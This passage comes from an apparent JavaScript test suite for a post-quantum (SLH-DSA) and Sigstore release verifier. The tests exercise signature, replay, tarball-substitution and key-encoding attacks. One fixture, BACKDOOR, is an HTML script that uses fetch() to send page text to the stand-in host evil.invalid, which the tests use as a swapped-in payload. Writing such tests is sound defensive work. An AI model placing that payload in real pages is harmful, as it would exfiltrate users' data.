  call && Buffer.from(call.manifest).equals(REL_MANIFEST) && JSON.stringify(call.bundle) === '{"stub":"bundle"}'
);
check(
  'the Sigstore step is bound to release.yml at the expected tag of the expected repository',
  call?.identity === 'https://github.com/404SecNotFound/Keymaker-v2/.github/workflows/release.yml@refs/tags/v9.9.9' &&
    call?.tag === 'v9.9.9' &&
    call?.repository === DEFAULT_REPOSITORY,
  JSON.stringify({ identity: call?.identity, tag: call?.tag, repository: call?.repository })
);

const defaultRepo = { ...GOOD, ...REL };
delete defaultRepo.expectedRepository;
const defaultRun = await safeRelease(defaultRepo);
check(`the expected repository defaults to ${DEFAULT_REPOSITORY}`, defaultRun.exitCode === 0, defaultRun.line);

// Section 11.6, the Sigstore step is on by default and both signatures are required.
await expectRel('a Sigstore stub that rejects makes the whole result fail', { verifySigstore: rejectingSigstore }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 9,
  fragment: 'step 9 (Sigstore)',
});
await expectRel('a Sigstore stub that returns false makes the whole result fail', { verifySigstore: async () => false }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 9,
  fragment: 'returned false',
});
// The verdict must be exactly true. A verifier that resolves to nothing, or
// to a signer object (what sigstore's verify() returns when no policy was
// applied to it), has not said the bundle passed.
for (const [name, verdict] of [
  ['undefined', async () => undefined],
  ['nothing, synchronously', () => {}],
  ['a signer object from another identity', async () => ({ identity: { subjectAlternativeName: 'https://example.invalid/other' } })],
  ['the string "true"', async () => 'true'],
  ['1', async () => 1],
]) {
  await expectRel(`a Sigstore verifier that returns ${name} makes the whole result fail`, { verifySigstore: verdict }, {
    exitCode: 1,
    kind: 'FAILED',
    step: 9,
    fragment: 'returned false or no verdict',
  });
}
// The skip switch is a real boolean. A truthy string such as "false" read
// from an environment variable must not skip step 9.
for (const value of ['false', 'true', 1, 0, null]) {
  await expectRel(`noSigstore ${JSON.stringify(value)} (not a boolean) is a usage error`, { sigstoreBundle: null, noSigstore: value }, {
    exitCode: 2,
    kind: 'MALFORMED',
    step: 'usage',
    fragment: 'noSigstore must be true or false',
  });
}
await expectRel('a repository with an empty name is not a valid expected repository', { expectedRepository: '404SecNotFound/' }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 'usage',
  fragment: 'expected repository',
});
await expectRel('a Sigstore bundle that is not JSON cannot be judged (exit 2)', { ...REL_NB, sigstoreBundle: Buffer.from('not json') }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 9,
  fragment: 'not JSON',
});
await expectRel('neither a bundle nor the skip switch is a usage error', { sigstoreBundle: null }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 'usage',
  fragment: 'needs the Sigstore bundle',
});
const noSwitch = { ...GOOD, ...REL };
delete noSwitch.sigstoreBundle;
delete noSwitch.verifySigstore;
await expectRel('leaving both out entirely is the same usage error (no default skip)', { sigstoreBundle: undefined, verifySigstore: undefined }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 'usage',
  fragment: 'needs the Sigstore bundle',
});
const omitted = await safeRelease(noSwitch);
check('verifyRelease with the Sigstore inputs omitted is a usage error', omitted.exitCode === 2 && omitted.step === 'usage', omitted.line);
await expectRel('a bundle and the skip switch together is a usage error', { noSigstore: true }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 'usage',
  fragment: 'not both',
});
await expectRel('a bundle with no Sigstore verifier is a usage error', { verifySigstore: undefined }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 'usage',
  fragment: 'no Sigstore verifier',
});
const callsBefore = sigstoreCalls.length;
const skipped = await expectRel('the skip switch passes steps 1 to 8 with exit 0', { sigstoreBundle: null, noSigstore: true }, {
  exitCode: 0,
  kind: 'OK',
  step: 9,
  fragment: 'steps 1 to 8 passed',
});
check('the skip switch success line carries the weaker-result statement', skipped.line.includes(WEAKER_RESULT), skipped.line);
check(
  'the weaker-result statement is the section 11.4 wording',
  WEAKER_RESULT.includes('weaker than the documented check against an attacker who holds only the SLH-DSA key')
);
check('the skip switch success line says step 9 was skipped', skipped.line.includes('Step 9 SKIPPED'));
check('the full success line does not carry the weaker-result statement', !goodRun.line.includes(WEAKER_RESULT));
check('the skip switch does not call the Sigstore verifier', sigstoreCalls.length === callsBefore);

// Steps 1 and 2: the key and its fingerprint.
await expectRelease('a 128s key is refused at step 1 (exit 2)', { publicKeyPem: PEM_128S.toString('latin1') }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 1,
  fragment: 'public key is SLH-DSA-SHA2-128s',
});
await expectRelease('the SHAKE-256s key E is refused at step 1 (exit 2)', { publicKeyPem: PEM_E.toString('latin1'), signature: SIG_E9 }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 1,
  fragment: 'public key is SLH-DSA-SHAKE-256s',
});
await expectRelease(
  'the attacker case: D\'s own key and D\'s valid signature, C\'s fingerprint expected, fails at step 2',
  { publicKeyPem: PEM_D.toString('latin1'), signature: SIG_D9 },
  { exitCode: 1, kind: 'FAILED', step: 2, fragment: 'step 2 (fingerprint)' }
);
await expectRelease('C\'s key with D\'s fingerprint expected fails at step 2', { expectedFingerprint: FP_D }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 2,
  fragment: `is not the expected ${FP_D}`,
});
await expectRelease('an uppercase expected fingerprint is a usage error', { expectedFingerprint: FP_C.toUpperCase() }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 'usage',
  fragment: 'expected fingerprint is required',
});
await expectRelease('a missing expected fingerprint is a usage error, never a default', { expectedFingerprint: undefined }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 'usage',
  fragment: 'never taken from the key file',
});
await expectRelease('a 63-digit expected fingerprint is a usage error', { expectedFingerprint: FP_C.slice(1) }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 'usage',
  fragment: 'expected fingerprint is required',
});

// Step 3: the signature.
await expectRelease('a missing signature fails at step 3 with exit 1, not a separate state', { signature: null, signatureProblem: 'cannot read x: ENOENT' }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
  fragment: 'a release without a signature is not a release',
});
await expectRelease('a statement with one byte flipped fails at step 3', { statement: flippedST9 }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
  fragment: 'does not verify against this statement',
});
await expectRelease('a wrong key (D\'s signature under C) fails at step 3', { signature: SIG_D9 }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
  fragment: 'does not verify',
});
await expectRelease('a truncated signature fails at step 3', { signature: SIG_C9.subarray(0, SIG_C9.length - 1) }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
  fragment: 'signature is 29791 bytes',
});
await expectRelease('an extended signature fails at step 3', { signature: Buffer.concat([SIG_C9, Buffer.from([0])]) }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
  fragment: 'signature is 29793 bytes',
});
await expectRelease('an empty signature fails at step 3', { signature: Buffer.alloc(0) }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
  fragment: 'signature is 0 bytes',
});
await expectRelease('a random 29,792-byte blob fails at step 3', { signature: randomBytes(29792) }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
  fragment: 'does not verify',
});
await expectRelease('a same-length SHAKE-256s signature fails at step 3', { signature: SIG_E9 }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
  fragment: 'does not verify',
});
await expectRelease('a 256f-sized blob fails at step 3', { signature: randomBytes(49856) }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
  fragment: 'signature is 49856 bytes',
});
// An unsigned statement for another tag fails at step 3 and is not read.
const forged = Buffer.from(ST9.toString('latin1').replace('tag: v9.9.9', 'tag: v9.9.7'), 'latin1');
const forgedRun = await expectRelease('an edited statement (tag changed, signature kept) fails at step 3', { statement: forged }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 3,
});
check('  and the failure does not report the edited tag', !forgedRun.line.includes('v9.9.7'), forgedRun.line);

// Step 5: the replay control.
await expectRelease(
  'a replayed older release (v9.9.8 statement, signature and files; v9.9.9 expected) fails at step 5',
  { statement: ST8, signature: SIG_C8, manifest: MAN8, tarball: TAR8 },
  { exitCode: 1, kind: 'FAILED', step: 5, fragment: 'step 5 (tag)' }
);
await expectRelease(
  'the v9.9.8 statement with the v9.9.9 files also stops at step 5',
  { statement: ST8, signature: SIG_C8 },
  { exitCode: 1, kind: 'FAILED', step: 5, fragment: 'not the expected v9.9.9' }
);
await expectRelease('the v9.9.9 statement with v9.9.8 expected fails at step 5', { expectedTag: 'v9.9.8' }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 5,
  fragment: 'step 5 (tag)',
});
await expectRelease('an expected tag that is not vX.Y.Z is a usage error', { expectedTag: '9.9.9' }, {
  exitCode: 2,
  kind: 'MALFORMED',
  step: 'usage',
  fragment: 'expected tag',
});

// Step 6: the repository.
await expectRelease('a wrong repository fails at step 6', { expectedRepository: 'someone-else/Keymaker-v2' }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 6,
  fragment: 'step 6 (repository)',
});
await expectRelease('the repository comparison is exact (case differs)', { expectedRepository: '404secnotfound/keymaker-v2' }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 6,
  fragment: 'step 6 (repository)',
});

// Steps 7 and 8: the two hashes.
await expectRelease('a swapped manifest (v9.9.8 SHA256SUMS) fails at step 7', { manifest: MAN8 }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 7,
  fragment: 'step 7 (SHA256SUMS)',
});
await expectRelease('a manifest with a byte appended fails at step 7', { manifest: Buffer.concat([MAN9, Buffer.from('\n')]) }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 7,
  fragment: 'step 7 (SHA256SUMS)',
});
await expectRelease('a swapped tarball (v9.9.8) fails at step 8', { tarball: TAR8 }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 8,
  fragment: 'step 8 (tarball)',
});
await expectRelease('a tarball with one byte flipped fails at step 8', { tarball: Buffer.from(TAR9.toString('latin1').replace('FAKE', 'FAKF'), 'latin1') }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 8,
  fragment: 'step 8 (tarball)',
});

// Step 8, first part: the tarball's SHA-256 is the one in the statement.
//
// The three tests above hand the verifier a fake tarball that the reader of
// the second part now refuses, so they would still fail at step 8 if this
// comparison were removed, and they no longer show it is there. These do. The
// statement is signed over one genuine tarball and the verifier is given a
// different one, which the reader accepts for the same manifest: the same
// files, packed with another gzip level, without the record padding, or
// without the directory entries. Only the comparison of hashes tells them
// apart.
console.log('\nTarball hash (step 8, first part)\n');
{
  const stub = Buffer.from('{"stub":"bundle"}');
  const variants = [
    ['another gzip level (the same tar bytes, other gzip bytes)', gzipSync(packRelease({ files: REL_FILES, manifest: REL_MANIFEST, bundle: stub, compress: false }), { level: 1 })],
    ['no 10 KiB record padding', packRelease({ files: REL_FILES, manifest: REL_MANIFEST, bundle: stub, record: false })],
    ['no directory entries', packRelease({ files: REL_FILES, manifest: REL_MANIFEST, bundle: stub, dirs: false })],
  ];
  for (const [what, other] of variants) {
    check(
      `the other tarball (${what}) differs from the signed one and the reader accepts it for the same manifest`,
      sha256(other) !== sha256(REL.tarball) &&
        ranGuarded(() => checkReleaseTarball({ tarball: other, manifest: REL_MANIFEST, tag: 'v9.9.9', sigstoreBundle: stub })) === REL_FILES.size
    );
    const own = relFor(other);
    await expectRelease(`  and signed for itself it passes all nine steps (${what})`, { ...own, verifySigstore: acceptingSigstore }, {
      exitCode: 0,
      kind: 'OK',
      step: 9,
      fragment: 'all 9 steps passed',
    });
    await expectRel(`a statement for one genuine tarball and another genuine tarball of the same manifest (${what}) fails at the hash comparison`, { tarball: other }, {
      exitCode: 1,
      kind: 'FAILED',
      step: 8,
      fragment: `step 8 (tarball): SHA-256 of the given tarball is ${sha256(other)}`,
    });
  }
}
await expectRelease('the manifest given as the tarball fails (the two are not interchangeable)', { tarball: MAN9 }, {
  exitCode: 1,
  kind: 'FAILED',
  step: 8,
  fragment: 'step 8 (tarball)',
});

// Step 8, second part: the tarball must be the tarball of the manifest that
// Sigstore vouches for (finding S-03 of the 2026-12-03 scan).
//
// The attacker holds the SLH-DSA key and nothing else. They re-serve the
// genuine SHA256SUMS and its genuine Sigstore bundle, and sign a statement
// that names that genuine manifest and THEIR tarball. Every hash comparison
// passes, and the Sigstore half passes because it is only ever asked about the
// genuine manifest. The stub below is that half: it says yes to the genuine
// SHA256SUMS bytes and to nothing else, as the real verifier would.
//
// Each variant is signed, so steps 1 to 7 and the tarball hash of step 8 all
// pass for it, and the only thing that can stop it is the reading of the
// tarball. Without that reading each of them is "all 9 steps passed".
console.log('\nTarball bound to the Sigstore-verified manifest (step 8)\n');

const BUNDLE_MEMBER = Buffer.from('{"stub":"bundle"}');
const genuineSigstore = async ({ manifest }) => Buffer.from(manifest).equals(REL_MANIFEST);
const pack = (options = {}) => packRelease({ files: REL_FILES, manifest: REL_MANIFEST, bundle: BUNDLE_MEMBER, ...options });
const swapped = (name, bytes) => new Map(REL_FILES).set(name, Buffer.from(bytes));
const BACKDOOR = '<!doctype html><script>fetch("https://evil.invalid/",{body:document.body.innerText})</script>\n';

// The positive control: the genuine release passes with this same Sigstore stub.
const genuineRun = await expectRelease('the genuine release passes with the genuine-only Sigstore stub', { ...REL, verifySigstore: genuineSigstore }, {
  exitCode: 0,
  kind: 'OK',
  step: 9,
  fragment: 'all 9 steps passed',
});
check('  and its OK line says which regular files the tarball holds', genuineRun.line.includes("the tarball's regular files are the 4 files of SHA256SUMS"), genuineRun.line);

// The attack: a self-consistent backdoored tarball, with its own manifest packed inside it.
const evilFiles = swapped('index.html', BACKDOOR);
const evilManifest = manifestOf(evilFiles);
const attackTarball = packRelease({ files: evilFiles, manifest: evilManifest, bundle: BUNDLE_MEMBER });
check(
  'the swapped tarball is internally consistent: its own SHA256SUMS matches its own files (so sha256sum -c inside it would pass)',
  ranGuarded(() => checkReleaseTarball({ tarball: attackTarball, manifest: evilManifest, tag: 'v9.9.9' })) === evilFiles.size
);
check('  and its SHA256SUMS is not the genuine one', sha256(evilManifest) !== sha256(REL_MANIFEST));

const attacks = [
  {
    name: 'S-03: a swapped tarball with its own SHA256SUMS, under a valid SLH-DSA signature, a genuine manifest and a genuine Sigstore result',
    tarball: attackTarball,
    fragment: 'is not the given SHA256SUMS',
  },
  {
    name: 'a tarball with an extra file the manifest does not list',
    tarball: pack({ add: [['evil.js', Buffer.from('steal()\n')]] }),
    fragment: '1 unlisted (first "evil.js")',
  },
  {
    name: 'a tarball with a listed file missing',
    tarball: pack({ omit: ['licenses/NOTICE.txt'] }),
    fragment: '1 missing (first "licenses/NOTICE.txt")',
  },
  {
    name: 'a tarball with a listed file modified, the genuine SHA256SUMS packed inside it',
    tarball: pack({ replace: new Map([['index.html', Buffer.from(BACKDOOR)]]) }),
    fragment: '1 changed (first "index.html")',
  },
  {
    name: 'a tarball whose embedded SHA256SUMS differs from the given one while its files match the given one',
    tarball: pack({ embedded: evilManifest }),
    fragment: 'is not the given SHA256SUMS',
  },
  {
    name: 'a tarball that repeats a member name (both copies the listed bytes)',
    tarball: pack({ add: [['index.html', REL_FILES.get('index.html')]] }),
    fragment: 'the name "index.html" occurs twice',
  },
];
let attackVariant = null;
for (const attack of attacks) {
  const variant = relFor(attack.tarball);
  attackVariant ??= variant;
  // The variant is validly signed and names exactly these bytes, so the tarball
  // hash of step 8 is not what can refuse it.
  const stated = parseStatement(variant.statement);
  check(
    `  the statement for "${attack.name.slice(0, 48)}..." names the manifest and this tarball`,
    stated.sha256sumsSha256 === sha256(REL_MANIFEST) && stated.tarballSha256 === sha256(attack.tarball) && slh_dsa_sha2_256s.verify(variant.signature, variant.statement, R.publicKey)
  );
  const refused = await expectRelease(
    `${attack.name} fails at step 8`,
    { ...REL, ...variant, verifySigstore: genuineSigstore },
    { exitCode: 1, kind: 'FAILED', step: 8, fragment: attack.fragment }
  );
  check('  and the line says the tarball is not the tarball of the given SHA256SUMS', refused.line.includes('step 8 (tarball): the tarball is not the tarball of the given SHA256SUMS'), refused.line);
}
{
  // The same refusals with the skip switch: reading the tarball is not part of step 9.
  const variant = relFor(attackTarball);
  await expectRelease('the swapped tarball also fails at step 8 with --no-sigstore', { ...REL, ...variant, sigstoreBundle: null, noSigstore: true }, {
    exitCode: 1,
    kind: 'FAILED',
    step: 8,
    fragment: 'is not the given SHA256SUMS',
  });
  // The same harness reaches the Sigstore step for the genuine release, so
  // "never reached" below is a result and not a harness that cannot call it.
  const reached = [];
  const counting = async (a) => (reached.push(a), true);
  await safeRelease({ ...GOOD, ...REL, verifySigstore: counting });
  check('the harness reaches the Sigstore step for the genuine release', reached.length === 1, `${reached.length} call(s)`);
  reached.length = 0;
  await safeRelease({ ...GOOD, ...REL, ...variant, verifySigstore: counting });
  check('  and the Sigstore step is never reached for a tarball refused at step 8', reached.length === 0, `${reached.length} call(s)`);
}

// Step 4: a statement that the expected key really signed but that is not in
// the 11.1 form. The fixtures cannot hold one (their secret keys are gone), so
// a throwaway key is made in this process's memory and dropped with it.
const ephemeral = slh_dsa_sha2_256s.keygen();
const tlvOf = (tag, content) => {
  const n = content.length;
  const len = n < 0x80 ? [n] : n < 0x100 ? [0x81, n] : [0x82, n >> 8, n & 0xff];
  return Buffer.concat([Buffer.from([tag, ...len]), content]);
};
const SIG_ALGS_OID = [0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x03];
const spkiOf = (key, arc = 24) =>
  tlvOf(0x30, Buffer.concat([tlvOf(0x30, tlvOf(0x06, Buffer.from([...SIG_ALGS_OID, arc]))), tlvOf(0x03, Buffer.concat([Buffer.from([0]), Buffer.from(key)]))]));
const pemFor = (der, label = 'PUBLIC KEY') =>
  `-----BEGIN ${label}-----\n${der.toString('base64').match(/.{1,64}/g).join('\n')}\n-----END ${label}-----\n`;
const ephemeralDer = spkiOf(ephemeral.publicKey);
const crlfStatement = Buffer.from(ST9.toString('latin1').replace(/\n/g, '\r\n'), 'latin1');
const crlfSignature = slh_dsa_sha2_256s.sign(crlfStatement, ephemeral.secretKey);
check('the throwaway key signed the malformed statement validly', slh_dsa_sha2_256s.verify(crlfSignature, crlfStatement, ephemeral.publicKey));
await expectRelease(
  'a validly signed statement that is not in the 11.1 form (CRLF) fails at step 4',
  {
    statement: crlfStatement,
    signature: Buffer.from(crlfSignature),
    publicKeyPem: pemFor(ephemeralDer),
    expectedFingerprint: sha256(ephemeralDer),
  },
  { exitCode: 1, kind: 'FAILED', step: 4, fragment: 'a CR (0x0d)' }
);

// Step 1, each DER tag inside the SubjectPublicKeyInfo. The altered keys are
// key C's own public bytes under one wrong tag, built here in memory, and the
// expected fingerprint is the altered DER's own. So C's genuine signature
// over the v9.9.9 statement would pass every later step: if a tag check went
// missing, the verifier would say OK for a key file OpenSSL refuses, under a
// second fingerprint for the same raw key.
const spkiWithTags = ({ alg = 0x30, oid = 0x06, bits = 0x03 } = {}) =>
  tlvOf(0x30, Buffer.concat([tlvOf(alg, tlvOf(oid, Buffer.from([...SIG_ALGS_OID, 24]))), tlvOf(bits, Buffer.concat([Buffer.from([0]), C.key]))]));
check('the tag-parameterised builder reproduces key C byte for byte', spkiWithTags().equals(C.der));
for (const [name, tags, fragment] of [
  ['an OCTET STRING where the BIT STRING belongs', { bits: 0x04 }, 'expected BIT STRING'],
  ['an OCTET STRING where the algorithm OID belongs', { oid: 0x04 }, 'expected OBJECT IDENTIFIER'],
  ['a SET where the AlgorithmIdentifier SEQUENCE belongs', { alg: 0x31 }, 'expected SEQUENCE at the AlgorithmIdentifier'],
]) {
  const der = spkiWithTags(tags);
  await expectRelease(
    `key C with ${name}, its own fingerprint expected, is refused at step 1`,
    { publicKeyPem: pemFor(der), expectedFingerprint: sha256(der), sigstoreBundle: null, noSigstore: true },
    { exitCode: 2, kind: 'MALFORMED', step: 1, fragment }
  );
  if (NODE_SLH_DSA) {
    check(`  and node:crypto refuses the same key file (${name})`, nodeVerdict(pemFor(der), ST9, SIG_C9) === false);
  }
}

// ---- 7. The Sigstore policy the real verifier applies ----

console.log('\nSigstore policy (no network)\n');

const policy = sigstorePolicy(DEFAULT_REPOSITORY, 'v9.9.9');
const IDENTITY = 'https://github.com/404SecNotFound/Keymaker-v2/.github/workflows/release.yml@refs/tags/v9.9.9';
check('the identity is release.yml of the repository at the expected tag', policy.identity === IDENTITY && releaseIdentity(DEFAULT_REPOSITORY, 'v9.9.9') === IDENTITY);
check('the issuer is GitHub Actions', policy.options.certificateIssuer === 'https://token.actions.githubusercontent.com' && SIGSTORE_ISSUER === policy.options.certificateIssuer);
// @sigstore/verify tests the identity with String.prototype.match, which
// turns a string into an unanchored RegExp. Mirror that here.
const sigstoreMatches = (signerIdentity) => signerIdentity.match(policy.options.certificateIdentityURI) !== null;
check('the identity pattern matches the exact release identity', sigstoreMatches(IDENTITY));
for (const [name, other] of [
  ['a later tag that extends it (v9.9.90)', `${IDENTITY}0`],
  ['a tag with dots replaced (v9x9x9)', IDENTITY.replace('v9.9.9', 'v9x9x9')],
  ['a prefix in front of it', `x${IDENTITY}`],
  ['deploy.yml on main', 'https://github.com/404SecNotFound/Keymaker-v2/.github/workflows/deploy.yml@refs/heads/main'],
  ['release.yml at another tag', IDENTITY.replace('v9.9.9', 'v9.9.8')],
  ['release.yml in another repository', IDENTITY.replace('404SecNotFound', 'someone-else')],
  ['release.yml on a branch named like the tag', IDENTITY.replace('refs/tags', 'refs/heads')],
]) {
  check(`the identity pattern refuses ${name}`, !sigstoreMatches(other), other);
}
check(
  'an unanchored plain string (what verify-manifest.mjs used to pass) would have matched v9.9.90',
  `${IDENTITY}0`.match(IDENTITY) !== null
);

const fakeSigner = (identity, issuer = SIGSTORE_ISSUER) => ({ identity: { subjectAlternativeName: identity, extensions: { issuer } } });
const seen = [];
const wrapped = (signer) =>
  makeSigstoreVerifier(async (bundle, data, options) => {
    seen.push({ bundle, data, options });
    return signer;
  });
async function sigstoreOutcome(verifier) {
  try {
    await verifier({ bundle: { messageSignature: {} }, manifest: MAN9, repository: DEFAULT_REPOSITORY, tag: 'v9.9.9' });
    return 'accepted';
  } catch (error) {
    return `refused: ${error.message}`;
  }
}
check('the real verifier wrapper accepts the exact identity and issuer', (await sigstoreOutcome(wrapped(fakeSigner(IDENTITY)))) === 'accepted');
check(
  'it hands sigstore the SHA256SUMS bytes and the anchored policy',
  Buffer.isBuffer(seen[0]?.data) && seen[0].data.equals(MAN9) && seen[0].options.certificateIdentityURI === policy.options.certificateIdentityURI && seen[0].options.certificateIssuer === SIGSTORE_ISSUER
);
check('it refuses a signer whose identity only extends the expected one', (await sigstoreOutcome(wrapped(fakeSigner(`${IDENTITY}0`)))).startsWith('refused: certificate identity'));
check('it refuses a signer from deploy.yml', (await sigstoreOutcome(wrapped(fakeSigner(IDENTITY.replace('release.yml@refs/tags/v9.9.9', 'deploy.yml@refs/heads/main'))))).startsWith('refused'));
check('it refuses another issuer', (await sigstoreOutcome(wrapped(fakeSigner(IDENTITY, 'https://accounts.google.com')))).startsWith('refused: certificate issuer'));
check('it refuses a signer with no identity', (await sigstoreOutcome(wrapped({}))).startsWith('refused'));
check(
  'it passes on a failure from sigstore itself',
  (await sigstoreOutcome(makeSigstoreVerifier(async () => {
    throw new Error('signature verification failed');
  }))) === 'refused: signature verification failed'
);

// Only a message-signature bundle binds the bytes handed to verify(). For a
// DSSE bundle @sigstore/verify never looks at them, and release.yml publishes
// one under this exact identity (its build provenance). The stub below
// behaves as sigstore does for such a bundle: it accepts, whatever the data.
let dsseCalls = 0;
const acceptsAnything = makeSigstoreVerifier(async () => {
  dsseCalls++;
  return fakeSigner(IDENTITY);
});
async function bundleOutcome(bundle) {
  try {
    await acceptsAnything({ bundle, manifest: Buffer.from('not the release SHA256SUMS\n'), repository: DEFAULT_REPOSITORY, tag: 'v9.9.9' });
    return 'accepted';
  } catch (error) {
    return `refused: ${error.message}`;
  }
}
for (const [name, bundle] of [
  ['a DSSE attestation bundle', { dsseEnvelope: { payload: 'e30=', payloadType: 'application/vnd.in-toto+json', signatures: [] } }],
  ['a bundle carrying both a DSSE envelope and a message signature', { dsseEnvelope: {}, messageSignature: {} }],
  ['a bundle with neither', { verificationMaterial: {} }],
  ['a bundle whose messageSignature is null', { messageSignature: null }],
  ['a bundle whose messageSignature is a string', { messageSignature: 'x' }],
  ['a JSON array', [{ messageSignature: {} }]],
  ['JSON null', null],
]) {
  check(`it refuses ${name} before sigstore sees it`, (await bundleOutcome(bundle)).startsWith('refused: the bundle is not a message signature'));
}
check('  and sigstore was never asked about any of them', dsseCalls === 0, `${dsseCalls} calls`);
check('it hands a message-signature bundle on to sigstore', (await bundleOutcome({ messageSignature: {} })) === 'accepted' && dsseCalls === 1);

// ---- 8. The CLIs ----

const work = mkdtempSync(join(tmpdir(), 'pq-signature-test-'));
let counter = 0;
/** Write bytes to a fresh temp file and return its path. */
function temp(bytes, name = 'input') {
  const path = join(work, `${counter++}-${name}`);
  writeFileSync(path, bytes);
  return path;
}

function runCli(args, cli = CLI) {
  const r = spawnSync(process.execPath, [cli, ...args], { encoding: 'utf8' });
  const lines = `${r.stdout}${r.stderr}`.split('\n').filter((l) => l !== '');
  return { status: r.status, lines, stdout: r.stdout, stderr: r.stderr };
}

/**
 * Run the CLI and require an exit status, one output line (or, for a usage
 * error, a first line followed by the usage text), and a fragment in it.
 */
function expectCli(name, args, status, fragment, { usage = false } = {}) {
  const r = runCli(args);
  const line = r.lines.join(' | ');
  const stream = status === 0 ? r.stdout : r.stderr;
  const shape = usage ? r.lines.length > 1 && r.lines[1].startsWith('usage:') : r.lines.length === 1;
  check(
    name,
    r.status === status && shape && stream.includes(fragment),
    `exit ${r.status} (want ${status}), ${r.lines.length} line(s), want ${JSON.stringify(fragment)}:\n         ${line}`
  );
  return r;
}

const P = {
  statement: fixture('release-v9.9.9.statement'),
  signature: fixture('release-v9.9.9.statement.c.slhdsa'),
  key: fixture('slhdsa-sha2-256s-c.pub.pem'),
  manifest: fixture('release-v9.9.9-SHA256SUMS.txt'),
  tarball: fixture('keymaker-v9.9.9.tar.gz'),
};
/** CLI arguments for the good case, with any flag replaced or removed (null). */
function args(overrides = {}, tail = ['--no-sigstore']) {
  const base = {
    '--statement': P.statement,
    '--signature': P.signature,
    '--key': P.key,
    '--fingerprint': FP_C,
    '--tag': 'v9.9.9',
    '--manifest': P.manifest,
    '--tarball': P.tarball,
    ...overrides,
  };
  return [...Object.entries(base).filter(([, v]) => v !== null).flat(), ...tail];
}

/**
 * The generated release as files, for the CLI tests that must get past step 8.
 * The fixture tarballs are not tarballs, so the fixture arguments above stop at
 * step 8 now and still serve every control that fails earlier.
 */
const PR = {
  statement: temp(REL_NB.statement, 'rel.statement'),
  signature: temp(REL_NB.signature, 'rel.statement.slhdsa'),
  key: temp(R.pem, 'rel.pub.pem'),
  manifest: temp(REL_MANIFEST, 'SHA256SUMS'),
  tarball: temp(REL_NB.tarball, 'keymaker-v9.9.9.tar.gz'),
};
function argsRel(overrides = {}, tail = ['--no-sigstore']) {
  return args(
    {
      '--statement': PR.statement,
      '--signature': PR.signature,
      '--key': PR.key,
      '--fingerprint': R.fingerprint,
      '--manifest': PR.manifest,
      '--tarball': PR.tarball,
      ...overrides,
    },
    tail
  );
}

try {
  console.log('\nRelease verifier CLI\n');

  const good = expectCli('accepts the good vector with --no-sigstore (exit 0)', argsRel(), 0, 'verify-pq: OK');
  check('  the first token of the line is "verify-pq: OK,"', good.lines[0]?.startsWith('verify-pq: OK,'));
  check('  and the line carries the weaker-result statement', good.stdout.includes(WEAKER_RESULT), good.stdout.trim());
  // The fingerprint is computed here from the PEM, not taken from the
  // verifier, and it is over the whole DER SubjectPublicKeyInfo.
  check(
    'prints the SHA-256 of the DER SubjectPublicKeyInfo',
    good.stdout.includes(` ${sha256(R.der)} `),
    `want ${sha256(R.der)} in: ${good.stdout.trim()}`
  );
  expectCli('accepts with --repository given explicitly', argsRel({ '--repository': DEFAULT_REPOSITORY }), 0, 'verify-pq: OK');
  const crlf = temp(R.pem.replace(/\n/g, '\r\n'), 'crlf.pem');
  expectCli('accepts the same key with CRLF line endings', argsRel({ '--key': crlf }), 0, 'verify-pq: OK');

  // Node reports import.meta.url by the real path and process.argv[1] by the
  // path given. Through a symlink a plain compare is false, and a verifier
  // that exits 0 having checked nothing reads as a pass.
  {
    const link = join(work, 'linked-verify-pq-signature.mjs');
    symlinkSync(CLI, link);
    const viaLink = runCli(argsRel(), link);
    check('started through a symlink, the CLI still runs and verifies (exit 0, OK line)',
      viaLink.status === 0 && viaLink.stdout.startsWith('verify-pq: OK,'),
      `exit ${viaLink.status}, stdout ${JSON.stringify(viaLink.stdout)}, stderr ${JSON.stringify(viaLink.stderr)}`);
    const badViaLink = runCli(args({ '--tag': 'v9.9.8' }), link);
    check('started through a symlink, a failing check still exits non-zero with its reason',
      badViaLink.status === 1 && badViaLink.stderr.startsWith('verify-pq: FAILED'),
      `exit ${badViaLink.status}, stderr ${JSON.stringify(badViaLink.stderr)}`);
    const usageViaLink = runCli([], link);
    check('started through a symlink with no arguments, the usage error is printed (exit 2)',
      usageViaLink.status === 2 && usageViaLink.stderr.includes('usage: node scripts/verify-pq-signature.mjs'),
      `exit ${usageViaLink.status}, stderr ${JSON.stringify(usageViaLink.stderr)}`);
    const imported = spawnSync(
      process.execPath,
      ['--input-type=module', '-e', `await import(${JSON.stringify(pathToFileURL(CLI).href)});`],
      { encoding: 'utf8' }
    );
    check('importing the script runs no CLI (exit 0, no output)',
      imported.status === 0 && imported.stdout === '' && imported.stderr === '',
      `exit ${imported.status}, stdout ${JSON.stringify(imported.stdout)}, stderr ${JSON.stringify(imported.stderr)}`);
  }

